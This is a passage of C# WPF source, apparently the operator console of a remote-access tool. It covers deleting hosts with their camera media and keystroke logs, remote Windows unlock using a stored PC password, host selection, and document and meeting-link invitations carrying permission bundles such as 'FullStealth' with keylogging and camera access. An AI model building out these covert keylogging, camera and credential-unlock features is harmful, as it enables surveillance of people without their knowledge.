    private async Task DeleteHostPanelButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _hostActionGuard.TryEnter();
        if (lease is null)
            return;

        if (DevicesList.SelectedItem is not DeviceDto device)
        {
            SetActivityStatus("Select a computer first.");
            return;
        }
        if (!_confirmationService.Confirm(
                "Delete Host",
                $"Delete {device.DisplayName}?\n\nThis permanently removes the host, its associated server records, camera media, keystrokes, invitations, and all local Gallery/Keylog files for this Host. This action cannot be undone.",
                isDestructive: true))
            return;
        try
        {
            await _adminVm.DeleteDeviceAsync(device.Id);
            var deletedFolders = LocalHostStorage.DeleteHostFolders(
                _galleryService.AccountCode,
                device.Id,
                device.DisplayName);
            SetActivityStatus(
                $"Host '{device.DisplayName}' permanently deleted" +
                (deletedFolders > 0 ? $" and {deletedFolders} local file folder(s) purged." : "."));
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void DevicesList_MouseDoubleClick(object sender, MouseButtonEventArgs e)
    {
        if (FindVisualParent<DataGridRow>(e.OriginalSource as DependencyObject) is null)
            return;
        if (DevicesList.SelectedItem is DeviceDto device)
            OpenPermissionsForDevice(device.Id);
    }





    private void IssueReEnrolButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => IssueReEnrolButton_ClickCoreAsync(sender, e), "IssueReEnrolButton_Click");

    private async Task IssueReEnrolButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (DevicesList.SelectedItem is not DeviceDto d)
            return;

        if (!d.ConsentedPermissions.HasFlag(DevicePermission.RemoteUnlock))
        {
            SetActivityStatus("Remote unlock is not enabled for this Host.");
            return;
        }

        try
        {
            if (await PromptAndStoreUnlockCredentialAsync(d))
            {
                SetActivityStatus($"Updated Windows unlock settings on '{d.DisplayName}'.");
            }
        }
        catch (OperationCanceledException)
        {
            SetActivityStatus("Unlock settings update cancelled.");
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }


    private void UnlockRemoteHostButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => UnlockRemoteHostButton_ClickCoreAsync(sender, e), "UnlockRemoteHostButton_Click");

    private async Task UnlockRemoteHostButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (_activeRemoteHost is not { } host)
            return;
        await UnlockOrWakeHostAsync(host, UnlockRemoteHostButton);
    }

    private async Task UnlockOrWakeHostAsync(DeviceDto host, Button button)
    {
        if (!host.ConsentedPermissions.HasFlag(DevicePermission.RemoteUnlock))
        {
            SetActivityStatus("Remote unlock is not granted for this Host.");
            return;
        }

        try
        {
            button.IsEnabled = false;
            if (!IsDeviceLive(host))
            {
                SetActivityStatus($"Waking {host.DisplayName}...");
                var wake = await _adminVm.WakeDeviceAndWaitAsync(host.Id);
                if (!wake.IsOnline)
                {
                    SetActivityStatus($"Wake packets sent ({wake.Sent}), but {host.DisplayName} is still offline. {wake.Message}");
                    return;
                }
                SetActivityStatus($"{host.DisplayName} is awake. Unlocking Windows...");
            }

            var result = await _adminVm.UnlockHostAsync(host.Id);
            if (!IsUnlockConfirmed(result))
            {
                var noStoredCredential = result.Message.Contains(
                    "No unlock credential",
                    StringComparison.OrdinalIgnoreCase);

                if (!noStoredCredential)
                {
                    // A saved password that no longer works must not be retried forever.
                    try { await _adminVm.ClearUnlockCredentialAsync(host.Id); }
                    catch { /* Best effort; the popup can still replace it. */ }
                }

                var initialError = noStoredCredential
                    ? null
                    : "Incorrect password. Please enter the current PC PIN/Password.";
                if (await PromptAndStoreUnlockCredentialAsync(host, initialError))
                {
                    result = new DeviceCommandResultDto(
                        host.Id,
                        Guid.Empty,
                        "UnlockHost",
                        Success: true,
                        "Host unlocked successfully.",
                        DateTimeOffset.UtcNow);
                }
            }

            if (IsUnlockConfirmed(result))
            {
                // The Host already confirmed the unlock. Clear the badge and disable
                // the Unlock button now instead of waiting for the next device poll,
                // which otherwise leaves a stale "Locked" screen for ~20 seconds.
                _hostLockedDuringConnect = false;
                _hostLockedDetail = null;
                SetHostLockedUi(false);
            }

            SetActivityStatus(result.Message.Contains("Host is not locked", StringComparison.OrdinalIgnoreCase)
                ? $"{host.DisplayName} is already unlocked."
                : result.Success
                    ? $"Unlock confirmed on {host.DisplayName}: {result.Message}"
                    : $"Unlock failed on {host.DisplayName}: {result.Message}");
        }
        catch (OperationCanceledException)
        {
            SetActivityStatus("Unlock cancelled.");
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
        finally
        {
            button.IsEnabled = true;
        }
    }

    private static bool IsUnlockConfirmed(DeviceCommandResultDto result) =>
        result.Success
        || result.Message.Contains("Host is not locked", StringComparison.OrdinalIgnoreCase);

    private async Task<bool> PromptAndStoreUnlockCredentialAsync(DeviceDto host, string? initialError = null)
    {
        var dialog = new UnlockCredentialDialog { Owner = this };
        if (!string.IsNullOrWhiteSpace(initialError))
            dialog.ShowError(initialError);

        dialog.TrySaveAsync = async (credential, _) =>
        {
            try
            {
                await _adminVm.SetUnlockCredentialAsync(host.Id, credential);
                var result = await _adminVm.UnlockHostAsync(host.Id);
                if (IsUnlockConfirmed(result))
                    return null;

                // Never keep a password that did not unlock the PC. The next Save
                // replaces it; Cancel leaves the Host with no stale credential.
                try { await _adminVm.ClearUnlockCredentialAsync(host.Id); }
                catch { /* Best effort. */ }
                return "Incorrect password. Please try again.";
            }
            catch (OperationCanceledException)
            {
                return "Unlock cancelled.";
            }
            catch (Exception ex)
            {
                return UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            }
        };

        try
        {
            if (dialog.ShowDialog() != true)
            {
                SetActivityStatus("Unlock cancelled.");
                return false;
            }

            SetActivityStatus($"Unlock confirmed on {host.DisplayName}.");
            return true;
        }
        finally
        {
            dialog.ClearSensitiveInput();
        }
    }

    private void SetUnlockCredentialMenuItem_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SetUnlockCredentialMenuItem_ClickCoreAsync(sender, e), "SetUnlockCredentialMenuItem_Click");

    private async Task SetUnlockCredentialMenuItem_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (_activeRemoteHost is not { } host)
        {
            SetActivityStatus("Select and connect to a Host first.");
            return;
        }

        if (await PromptAndStoreUnlockCredentialAsync(host))
            SetActivityStatus($"Unlock credential sealed on {host.DisplayName}.");
    }

    private void RemoteScreenHostSelector_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_activeSessionId is null && RemoteScreenHostSelector.SelectedItem is DeviceDto selected)
        {
            _activeRemoteHost = selected;
            _lastRemoteHostSelectionId = selected.Id;
            if (selected.Id == TestRemoteControlOptionId)
            {
                _controlMode = ControlMode.Shared;
                SetControlModeSelection(ControlMode.Shared);
                _privacyScreenEnabled = false;
                SetPrivacySelection(false);
                ConnectionHostIpText.Text = "Host IP: This PC";
                ConnectionStatusHeadlineText.Text = "Local PC";
                ConnectionStatusDetailText.Text = "Runs the real Host agent on this computer.";
                UpdateSessionControlButtons(isConnected: false, _sessionClient.ActiveSessionPermissions);
                UpdateRemoteScreenConnectButton();
                _ = RefreshTestComputerStatusAsync();
                return;
            }
            _controlMode = _preferredPrivacyScreenEnabled
                ? ControlMode.Exclusive
                : _preferredControlMode;
            SetControlModeSelection(_controlMode);
            _privacyScreenEnabled = _preferredPrivacyScreenEnabled;
            SetPrivacySelection(_privacyScreenEnabled);
            UpdateSessionControlButtons(isConnected: false, _sessionClient.ActiveSessionPermissions);
            ConnectionHostIpText.Text = $"Host IP: {HostAddressForDisplay(selected.ObservedPublicIp, selected.ReportedPrivateIp, selected)}";
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.ForSelectedHost(selected));
            UpdateRemoteScreenConnectButton();
        }
    }

    private void RemoteScreenConnectButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RemoteScreenConnectButton_ClickCoreAsync(sender, e), "RemoteScreenConnectButton_Click");

    private async Task RemoteScreenConnectButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _connectGuard.TryEnter();
        if (lease is null)
            return;

        if (_activeSessionId is not null)
        {
            await DisconnectActiveSessionAsync();
            UpdateRemoteScreenConnectButton();
            return;
        }

        if (RemoteScreenHostSelector.SelectedItem is not DeviceDto selected)
        {
            SetActivityStatus("Select a Host first.");
            return;
        }

        RemoteScreenConnectButton.IsEnabled = false;
        try
        {
            RemoteScreenConnectButton.Content = "Connecting...";
            if (selected.Id == TestRemoteControlOptionId)
                await ConnectTestRemoteControlFromSelectorAsync(askBeforeDownload: true);
            else
                await StartRemoteSessionAsync(selected);
        }
        finally
        {
            UpdateRemoteScreenConnectButton();
        }
    }

    private void ScheduleSynchronizeRemoteHostChoices()
    {
        if (_remoteHostSyncQueued)
            return;

        _remoteHostSyncQueued = true;
        Dispatcher.BeginInvoke(new Action(() =>
        {
            _remoteHostSyncQueued = false;
            SynchronizeRemoteHostChoices();
        }), System.Windows.Threading.DispatcherPriority.Background);
    }

    private void SynchronizeRemoteHostChoices()
    {
        if (RemoteScreenHostSelector is null)
            return;

        var selectedId = (RemoteScreenHostSelector.SelectedItem as DeviceDto)?.Id
            ?? _lastRemoteHostSelectionId;
        _remoteHostChoices.Clear();
        var localName = _testHostManager.TestComputerName;
        _remoteHostChoices.Add(new DeviceDto(
            Id: TestRemoteControlOptionId,
            DisplayName: localName,
            OperatingSystem: "Windows",
            AppVersion: string.Empty,
            PublicKeyFingerprint: string.Empty,
            Status: DeviceStatus.Offline,
            IsApproved: true,
            IsRevoked: false,
            UnattendedAccessEnabled: false,
            RegisteredAt: DateTimeOffset.MinValue,
            LastOnlineAt: null,
            Capabilities: new DeviceCapabilitiesDto(0, false, false, string.Empty, false, false),
            EffectivePermissions: DevicePermissionBundles.All));

        // The real locally-registered Host is represented by the single Local PC entry above;
        // showing it again under its machine name creates duplicate local entries.
        foreach (var host in _adminVm.AllDevices.Where(host =>
                     host.IsApproved
                     && !host.IsRevoked
                     && !IsThisMachine(host)))
        {
            _remoteHostChoices.Add(host);
        }

        // A live session must keep the selected Host visible even while a device refresh has
        // temporarily removed it from AllDevices (offline/revoked/renamed). This is the
        // invariant behind the "Host name stays in the dropdown throughout" requirement.
        var activeHost = _activeRemoteHost;
        if (activeHost is not null
            && activeHost.Id != TestRemoteControlOptionId
            && !_remoteHostChoices.Any(choice => choice.Id == activeHost.Id))
        {
            _remoteHostChoices.Add(activeHost);
        }

        if (selectedId is Guid id)
        {
            var restore = _remoteHostChoices.FirstOrDefault(choice => choice.Id == id);
            if (restore is not null)
            {
                RemoteScreenHostSelector.SelectedItem = restore;
                _lastRemoteHostSelectionId = restore.Id;
            }
        }
        else if (activeHost is not null && activeHost.Id != TestRemoteControlOptionId)
        {
            var activeChoice = _remoteHostChoices.FirstOrDefault(choice => choice.Id == activeHost.Id);
            if (activeChoice is not null)
            {
                RemoteScreenHostSelector.SelectedItem = activeChoice;
                _lastRemoteHostSelectionId = activeChoice.Id;
            }
        }
    }

    private void SyncRemoteScreenHostSelection(DeviceDto? preferred = null)
    {
        if (RemoteScreenHostSelector is null)
            return;

        var targetId = preferred?.Id
            ?? _activeRemoteHost?.Id
            ?? (RemoteScreenHostSelector.SelectedItem as DeviceDto)?.Id
            ?? _lastRemoteHostSelectionId;
        if (targetId is not Guid id)
            return;

        var current = _adminVm.AllDevices.FirstOrDefault(d =>
            d.Id == id && d.IsApproved && !d.IsRevoked);
        if (current is null && _activeRemoteHost is { } active && active.Id == id)
            current = active;
        if (current is null)
            current = _remoteHostChoices.FirstOrDefault(choice => choice.Id == id);
        if (current is null)
        {
            if (_activeSessionId is null)
                RemoteScreenHostSelector.SelectedItem = null;
            return;
        }

        if (!ReferenceEquals(RemoteScreenHostSelector.SelectedItem, current))
            RemoteScreenHostSelector.SelectedItem = current;
        _lastRemoteHostSelectionId = current.Id;
    }

    private void UpdateRemoteScreenConnectButton()
    {
        if (RemoteScreenConnectButton is null)
            return;
        var connected = _activeSessionId is not null;
        RemoteScreenConnectButton.Content = connected ? "Disconnect" : "Connect";
        RemoteScreenConnectButton.Style = (Style)FindResource(connected ? "DangerButtonStyle" : "SuccessButtonStyle");
        var selectedHost = RemoteScreenHostSelector.SelectedItem as DeviceDto;
        var localTest = selectedHost?.Id == TestRemoteControlOptionId;
        var hasBalance = _adminVm.IsAdmin || _adminVm.HostCreditBalance >= ConnectionAccessPolicy.ViewOnlyCost;
        var canConnect = connected || (selectedHost is not null && (localTest || hasBalance));
        RemoteScreenConnectButton.IsEnabled = canConnect;
        RemoteScreenConnectButton.ToolTip = !connected && selectedHost is not null && !localTest && !hasBalance
            ? ConnectionAccessPolicy.RequiredBalanceMessage(ConnectionAccessLevel.ViewOnly)
            : null;
        RemoteScreenHostSelector.IsEnabled = !connected && !_hostConnectionBusy;
    }







    private static bool IsDeviceLive(DeviceDto device) =>
        device.Status is DeviceStatus.Online or DeviceStatus.InSession;

    private static string HostAddressForDisplay(string? publicIp, string? privateIp, DeviceDto? device = null) =>
        !string.IsNullOrWhiteSpace(publicIp)
            ? publicIp!
            : !string.IsNullOrWhiteSpace(privateIp)
                ? privateIp!
                : !string.IsNullOrWhiteSpace(device?.ObservedPublicIp)
                    ? device!.ObservedPublicIp!
                    : !string.IsNullOrWhiteSpace(device?.ReportedPrivateIp)
                        ? device!.ReportedPrivateIp!
                        : "Unavailable";


    private void InviteBundleCombo_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (InvitePermViewScreenCheck is null || _suppressInvitationPermissionUi)
            return;
        var tag = (InviteBundleCombo.SelectedItem as ComboBoxItem)?.Tag as string ?? "FullStealth";
        var perms = tag switch
        {
            "FullStealth" => DevicePermissionBundles.FullStealth,
            "StandardControl" => DevicePermissionBundles.StandardControl,
            "ViewScreen" => DevicePermission.ViewScreen,
            _ => DevicePermissionBundles.StandardControl
        };
        perms = DevicePermissionGroups.Normalize(perms);
        _suppressInvitationPermissionUi = true;
        try
        {
            InvitePermViewScreenCheck.IsChecked = perms.HasFlag(DevicePermission.ViewScreen);
            InvitePermKeyboardMouseCheck.IsChecked =
                (perms & DevicePermissionGroups.InputControl) == DevicePermissionGroups.InputControl;
            InvitePermCameraAudioCheck.IsChecked = DevicePermissionGroups.AllowsCameraAudio(perms);
            InvitePermKeylogCheck.IsChecked = perms.HasFlag(DevicePermission.KeylogAccess);
            InvitePermUnlockCheck.IsChecked = perms.HasFlag(DevicePermission.RemoteUnlock);
            ApplyInvitePermissionCeiling(_invitePermissionBaseCeiling);
        }
        finally
        {
            _suppressInvitationPermissionUi = false;
        }
        UpdateSelectedInvitationDirtyState();
    }

    private void ApplyInvitePermissionCeiling(DevicePermission ceiling)
    {
        var tier = _adminVm.IsAdmin
            ? ConnectionAccessLevel.FullAccess
            : ConnectionAccessPolicy.AffordableLevel(_adminVm.HostCreditBalance);
        var tierPermissions = tier switch
        {
            ConnectionAccessLevel.FullAccess => DevicePermissionBundles.FullStealth,
            ConnectionAccessLevel.StandardControl => ConnectionAccessPolicy.StandardControlPermissions,
            _ => DevicePermission.ViewScreen
        };
        _invitePermissionCeiling = DevicePermissionGroups.Normalize(ceiling & tierPermissions);

        var bundleCombo = InviteBundleCombo;
        if (bundleCombo is null || InvitePermViewScreenCheck is null)
            return;

        var selectedTag = (bundleCombo.SelectedItem as ComboBoxItem)?.Tag as string;
        if (!_suppressInvitationPermissionUi
            && (selectedTag == "FullStealth" && (int)tier < (int)ConnectionAccessLevel.FullAccess
                || selectedTag == "StandardControl" && (int)tier < (int)ConnectionAccessLevel.StandardControl))
        {
            _suppressInvitationPermissionUi = true;
            try
            {
                bundleCombo.SelectedIndex = (int)tier >= (int)ConnectionAccessLevel.StandardControl ? 1 : 2;
            }
            finally
            {
                _suppressInvitationPermissionUi = false;
            }
        }

        foreach (var item in bundleCombo.Items.OfType<ComboBoxItem>())
        {
            var tag = item.Tag as string;
            item.IsEnabled = tag switch
            {
                "FullStealth" => tier == ConnectionAccessLevel.FullAccess,
                "StandardControl" => (int)tier >= (int)ConnectionAccessLevel.StandardControl,
                _ => true
            };
        }

        var checkboxes = new (CheckBox Box, DevicePermission Permission)[]
        {
            (InvitePermViewScreenCheck, DevicePermission.ViewScreen),
            (InvitePermKeyboardMouseCheck, DevicePermissionGroups.InputControl),
            (InvitePermKeylogCheck, DevicePermission.KeylogAccess),
            (InvitePermUnlockCheck, DevicePermission.RemoteUnlock)
        };

        foreach (var (box, permission) in checkboxes)
        {
            var viewOnly = string.Equals(
                (InviteBundleCombo?.SelectedItem as ComboBoxItem)?.Tag as string,
                "ViewScreen",
                StringComparison.Ordinal);
            var allowed = _invitePermissionCeiling.HasFlag(permission)
                && !(viewOnly && (permission is DevicePermission.ControlMouse or DevicePermission.ControlKeyboard));
            box.IsEnabled = allowed;
            box.Visibility = allowed ? Visibility.Visible : Visibility.Collapsed;
            if (!allowed)
                box.IsChecked = false;
        }

        var cameraAudioAllowed = DevicePermissionGroups.AllowsCameraAudio(_invitePermissionCeiling);
        InvitePermCameraAudioCheck.IsEnabled = cameraAudioAllowed;
        InvitePermCameraAudioCheck.Visibility = cameraAudioAllowed ? Visibility.Visible : Visibility.Collapsed;
        if (!cameraAudioAllowed)
            InvitePermCameraAudioCheck.IsChecked = false;
    }

    private void InviteDocumentsTabButton_Click(object sender, RoutedEventArgs e) =>
        ShowCreateInvitationKind(InvitationLinkKind.Document);

    private void InviteMeetingTabButton_Click(object sender, RoutedEventArgs e) =>
        ShowCreateInvitationKind(SelectedMeetingKind());

    /// <summary>
    /// Switches only the Create Invites surface. Background refresh and link selection must
    /// never reset the invitation type the user is currently building.
    /// </summary>
    private void ShowCreateInvitationKind(InvitationLinkKind kind)
    {
        var changed = _createInvitationKind != kind;
        _createInvitationKind = kind;
        if (changed)
        {
            _selectedInvitationId = null;
            _selectedInvitationIsConnection = false;
            InviteDocNameBox.Text = string.Empty;
            InviteMeetingLinkNameBox.Text = string.Empty;
            InviteDocUploadPathBox.Text = string.Empty;
            GeneratedInviteMetaText.Text = string.Empty;
            GeneratedInviteLinkBox.Text = string.Empty;
            ClearInvitationPreview();
            ShowInvitationPreviewKind(kind);
        }
        ApplyCreateInvitationKindUi(kind);
    }

    private void ApplyCreateInvitationKindUi(InvitationLinkKind kind)
    {
        _createInvitationKind = kind;
        var isMeeting = InvitationLinkKinds.IsMeeting(kind);
        InviteDocumentsPanel.Visibility = isMeeting ? Visibility.Collapsed : Visibility.Visible;
        InviteMeetingPanel.Visibility = isMeeting ? Visibility.Visible : Visibility.Collapsed;
        GenerateInvitationButton.Visibility = isMeeting ? Visibility.Collapsed : Visibility.Visible;
        CreateMeetingLinkButton.Visibility = isMeeting ? Visibility.Visible : Visibility.Collapsed;
        InviteDocumentsTabButton.Style = (Style)FindResource(isMeeting ? "SecondaryButtonStyle" : "PrimaryButtonStyle");
        InviteMeetingTabButton.Style = (Style)FindResource(isMeeting ? "PrimaryButtonStyle" : "SecondaryButtonStyle");
        if (isMeeting)
        {
            var provider = kind switch
            {
                InvitationLinkKind.MicrosoftTeams => "MicrosoftTeams",
                InvitationLinkKind.GoogleMeet => "GoogleMeet",
                _ => "Zoom"
            };
            foreach (ComboBoxItem item in InviteMeetingProviderCombo.Items)
            {
                if (string.Equals(item.Tag as string, provider, StringComparison.OrdinalIgnoreCase))
                {
                    InviteMeetingProviderCombo.SelectedItem = item;
                    break;
                }
            }

            var currentName = InviteMeetingLinkNameBox.Text.Trim();
            if (string.IsNullOrWhiteSpace(currentName)
                || string.Equals(currentName, _autoMeetingLinkName, StringComparison.Ordinal))
            {
                SetDefaultMeetingLinkName(kind);
            }
        }
        InvitationLinkHintText.Text = isMeeting
            ? "Create a named meeting link for the selected provider."
            : "Create a document invitation with a generated preview and download.";
    }

    private void ShowInvitationPreviewKind(InvitationLinkKind kind)
    {
        var isMeeting = InvitationLinkKinds.IsMeeting(kind);
        var hasSelection = _selectedInvitationId is not null;
        InvitationPreviewHeadingText.Text = isMeeting ? "Meeting Link" : "Document Preview";
        InviteLinkEmptyHintText.Visibility = hasSelection ? Visibility.Collapsed : Visibility.Visible;
        CloseInvitationPreviewButton.Visibility = hasSelection ? Visibility.Visible : Visibility.Collapsed;
        InviteDocumentLinkPanel.Visibility = hasSelection && !isMeeting ? Visibility.Visible : Visibility.Collapsed;
        InviteMeetingLinkPanel.Visibility = hasSelection && isMeeting ? Visibility.Visible : Visibility.Collapsed;
    }

    private Task EnsureInvitationPreviewWebViewAsync() =>
        _invitePreviewInitTask ??= InitializeInvitationPreviewWebViewAsync();

    private async Task InitializeInvitationPreviewWebViewAsync()
    {
        try
        {
            var webViewData = Path.Combine(Path.GetTempPath(), "LeoAccessWebView2InvitePreview");
            Directory.CreateDirectory(webViewData);
            var environment = await CoreWebView2Environment.CreateAsync(userDataFolder: webViewData);
            await InviteDocumentPreviewWebView.EnsureCoreWebView2Async(environment);
            InviteDocumentPreviewWebView.CoreWebView2.Settings.AreDevToolsEnabled = false;
            InviteDocumentPreviewWebView.CoreWebView2.Settings.AreDefaultContextMenusEnabled = false;
            InviteDocumentPreviewWebView.CoreWebView2.Settings.AreBrowserAcceleratorKeysEnabled = false;
            InviteDocumentPreviewWebView.CoreWebView2.Settings.IsZoomControlEnabled = false;
            InviteDocumentPreviewWebView.CoreWebView2.Settings.IsPinchZoomEnabled = false;
            InviteDocumentPreviewWebView.CoreWebView2.Settings.IsSwipeNavigationEnabled = false;
            InviteDocumentPreviewWebView.CoreWebView2.NavigationCompleted += OnInvitePreviewNavigationCompleted;
            _invitePreviewReady = true;
        }
        catch
        {
            _invitePreviewInitTask = null;
            throw;
        }
    }

    private void OpenInvitationPreviewButton_Click(object sender, RoutedEventArgs e)
    {
        if (_selectedInvitationId is not Guid invitationId)
        {
            SetActivityStatus("Select a document invitation first.");
            return;
        }
        if (InvitationLinksGrid.SelectedItem is InvitationViewItem
            {
                IsExpired: true
            })
        {
            SetActivityStatus("This invitation has expired. The document preview is disabled.");
            return;
        }

        _ = LoadInvitationDocumentPreviewAsync(invitationId);
    }

    private void InviteDocumentPreviewWebView_PreviewMouseLeftButtonDown(object sender, MouseButtonEventArgs e)
    {
        // Clicking the document focuses Chromium's PDF viewer, so Page Up/Page Down scroll it.
        FocusInvitationDocumentPreview();
    }

    private void InviteDocumentPreviewWebView_IsVisibleChanged(object sender, DependencyPropertyChangedEventArgs e)
    {
        if (InvitationPreviewClickProxy is null)
            return;

        // The transparent focus proxy is only needed until the operator clicks the
        // document once; after that Chromium owns the keyboard natively.
        InvitationPreviewClickProxy.Visibility = InviteDocumentPreviewWebView.Visibility == Visibility.Visible
            ? Visibility.Visible
            : Visibility.Collapsed;
    }

    private void InvitationPreviewClickProxy_MouseLeftButtonDown(object sender, MouseButtonEventArgs e)
    {
        InvitationPreviewClickProxy.Visibility = Visibility.Collapsed;
        FocusInvitationDocumentPreview();
        e.Handled = true;
    }

    private void FocusInvitationDocumentPreview()
    {
        try
        {
            InviteDocumentPreviewWebView.Focus();
            if (_invitePreviewReady && InviteDocumentPreviewWebView.CoreWebView2 is not null)
            {
                // Put the keyboard focus inside Chromium's PDF surface as well as the WPF
                // host, so Page Up / Page Down reach the document viewer.
                InviteDocumentPreviewWebView.CoreWebView2.ExecuteScriptAsync(
                    "window.focus(); document.body && document.body.focus();");
            }
        }
        catch
        {
            // Focus is best effort; the PDF viewer still works if Chromium refuses focus.
        }
    }

    private void CloseInvitationDocumentPreview()
    {
        _invitePreviewLoadVersion++;
        _invitePreviewNavigationVersion = -1;
        _invitePreviewLoadedId = null;
        _invitePreviewLoadingId = null;
        _invitePreviewDocumentPath = null;
        if (_invitePreviewReady && InviteDocumentPreviewWebView.CoreWebView2 is not null)
        {
            try { InviteDocumentPreviewWebView.CoreWebView2.Navigate("about:blank"); } catch { }
        }
        if (InviteDocumentPreviewWebView is not null)
            InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
        if (InviteDocumentPreviewBorder is not null)
            InviteDocumentPreviewBorder.Visibility = Visibility.Collapsed;
        if (OpenInvitationPreviewButton is not null)
        {
            OpenInvitationPreviewButton.Visibility =
                _selectedInvitationId is not null ? Visibility.Visible : Visibility.Collapsed;
            OpenInvitationPreviewButton.IsEnabled = true;
        }
        if (InviteDocumentPreviewPlaceholderText is not null)
        {
            InviteDocumentPreviewPlaceholderText.Text = "Preview closed. Click Preview Document to reopen it.";
            InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
        }
    }

    private void OnInvitePreviewNavigationCompleted(object? sender, CoreWebView2NavigationCompletedEventArgs e)
    {
        if (_invitePreviewLoadingId is not Guid invitationId)
            return;
        if (_invitePreviewNavigationVersion < 0
            || _invitePreviewNavigationVersion != _invitePreviewLoadVersion
            || _selectedInvitationId != invitationId)
        {
            return;
        }

        var source = InviteDocumentPreviewWebView.CoreWebView2?.Source ?? string.Empty;
        if (source.StartsWith("about:", StringComparison.OrdinalIgnoreCase))
            return;

        if (e.IsSuccess)
        {
            _invitePreviewLoadedId = invitationId;
            InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Collapsed;
            InviteDocumentPreviewWebView.Visibility = Visibility.Visible;
            OpenInvitationPreviewButton.Visibility = Visibility.Collapsed;
        }
        else
        {
            InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
            InviteDocumentPreviewPlaceholderText.Text =
                "The generated document preview could not be opened.";
            InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
            OpenInvitationPreviewButton.Visibility = Visibility.Visible;
        }
    }

    private async Task LoadInvitationDocumentPreviewAsync(Guid invitationId)
    {
        if (InviteDocumentPreviewWebView is null)
            return;

        // Re-selecting the same invitation is a no-op: re-navigating the PDF viewer caused
        // visible white flashes and reset the page zoom every refresh.
        OpenInvitationPreviewButton.Visibility = Visibility.Collapsed;
        InviteDocumentPreviewBorder.Visibility = Visibility.Visible;
        if (_invitePreviewReady
            && _invitePreviewLoadedId == invitationId
            && _invitePreviewDocumentPath is { Length: > 0 } loadedPath
            && File.Exists(loadedPath))
        {
            InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Collapsed;
            InviteDocumentPreviewWebView.Visibility = Visibility.Visible;
            return;
        }

        InviteLinkEmptyHintText.Visibility = Visibility.Collapsed;
        InviteMeetingLinkPanel.Visibility = Visibility.Collapsed;
        InviteDocumentLinkPanel.Visibility = Visibility.Visible;

        // Keep the previous page visible while the next document loads so switching selections
        // does not flicker. The placeholder is only needed before the first preview exists.
        if (_invitePreviewLoadedId is null)
        {
            InviteDocumentPreviewPlaceholderText.Text = "Rendering the generated document preview...";
            InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
            InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
        }

        var loadVersion = ++_invitePreviewLoadVersion;
        _invitePreviewNavigationVersion = -1;
        _invitePreviewLoadingId = invitationId;

        try
        {
            var pdfBytes = await _adminVm.DownloadInvitationPreviewAsync(invitationId);
            if (loadVersion != _invitePreviewLoadVersion || _selectedInvitationId != invitationId)
                return;

            var previewDir = Path.Combine(Path.GetTempPath(), "LeoAccessInvitePreview");
            Directory.CreateDirectory(previewDir);
            CleanupInvitationPreviewFiles(previewDir, invitationId, currentPath: null);
            // A unique file per load guarantees a real document navigation. Reusing one
            // path with a #fragment lets Chromium treat reopen as a same-document jump
            // and skip NavigationCompleted.
            var previewPath = Path.Combine(previewDir, $"{invitationId:N}_{loadVersion}.pdf");
            await File.WriteAllBytesAsync(previewPath, pdfBytes);
            if (loadVersion != _invitePreviewLoadVersion || _selectedInvitationId != invitationId)
            {
                TryDeleteInvitationPreviewFile(previewPath);
                return;
            }

            await EnsureInvitationPreviewWebViewAsync();
            if (loadVersion != _invitePreviewLoadVersion || _selectedInvitationId != invitationId)
            {
                TryDeleteInvitationPreviewFile(previewPath);
                return;
            }

            _invitePreviewDocumentPath = previewPath;
            _invitePreviewLoadingId = invitationId;
            _invitePreviewNavigationVersion = loadVersion;
            CleanupInvitationPreviewFiles(previewDir, invitationId, previewPath);
            // Chromium's PDF viewer honours these parameters; they keep the document fitted
            // inside the panel without its own zoom controls or side pane.
            var uri = new Uri(previewPath).AbsoluteUri + "#toolbar=0&navpanes=0&view=FitH&zoom=page-width";
            InviteDocumentPreviewWebView.CoreWebView2.Navigate(uri);
        }
        catch (Exception ex)
        {
            if (loadVersion != _invitePreviewLoadVersion || _selectedInvitationId != invitationId)
                return;

            InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
            InviteDocumentPreviewPlaceholderText.Text =
                $"The generated document preview could not be opened. {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
            InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
            OpenInvitationPreviewButton.Visibility = Visibility.Visible;
        }
    }

    private static void CleanupInvitationPreviewFiles(string previewDir, Guid invitationId, string? currentPath)
    {
        try
        {
            foreach (var file in Directory.EnumerateFiles(previewDir, $"{invitationId:N}*.pdf"))
            {
                if (currentPath is not null
                    && string.Equals(Path.GetFullPath(file), Path.GetFullPath(currentPath), StringComparison.OrdinalIgnoreCase))
                {
                    continue;
                }
                if (currentPath is null
                    || !string.Equals(Path.GetFullPath(file), Path.GetFullPath(currentPath), StringComparison.OrdinalIgnoreCase))
                {
                    TryDeleteInvitationPreviewFile(file);
                }
            }
        }
        catch
        {
            // Best-effort temp cleanup; an open WebView2 file lock just retries next load.
        }
    }

    private static void TryDeleteInvitationPreviewFile(string path)
    {
        try { File.Delete(path); } catch { }
    }

    private void ClearInvitationComposerFields()
    {
        _suppressInvitationPermissionUi = true;
        try
        {
